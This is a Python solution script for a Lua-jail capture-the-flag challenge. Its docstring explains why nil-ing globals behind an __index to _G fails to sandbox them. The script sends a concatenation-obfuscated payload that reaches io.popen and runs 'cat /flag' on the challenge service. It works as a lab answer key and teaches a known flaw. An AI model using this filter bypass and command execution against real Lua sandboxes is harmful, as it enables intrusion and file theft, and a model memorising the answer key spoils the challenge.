#!/usr/bin/env python3
"""Solution for misc-luajail-sandbox ("paperdesk lua console").

The sandbox is built the way people usually build one:

    local env = setmetatable({}, { __index = _G })
    env["os"] = nil        -- "removed"
    env["io"] = nil

Setting a key to nil does not create a key, so the sandbox table stays empty
and every lookup falls through `__index` to the real `_G` - including the
names the jail believes it removed. The globals were never removed; the table
just has no opinion about them.

The text filter is a second, independent obstacle: `os`, `io`, `popen`,
`cat`, `flag` are all rejected as substrings, so the names are assembled with
Lua's concatenation operator at runtime.

Usage:  python3 solution/solve.py [--host 127.0.0.1] [--port 8095]
"""
import argparse
import re
import socket
import sys

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")


def payload() -> str:
    # _G["i".."o"]["po".."pen"]("c".."at /fl".."ag"):read("a")
    return ('print(_G["i".."o"]["po".."pen"]("c".."at /fl".."ag"):read("a"))')


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8095)
    args = ap.parse_args()

    src = payload()
    print(f"[*] payload: {src}")
    with socket.create_connection((args.host, args.port), timeout=10) as s:
        s.sendall(src.encode() + b"\n")
        s.settimeout(8)
        out = b""
        while True:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            out += chunk

    text = out.decode("utf-8", "replace")
    print(text.strip())
    m = FLAG_RE.search(text)
    if not m:
        print("[-] no flag in the response")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
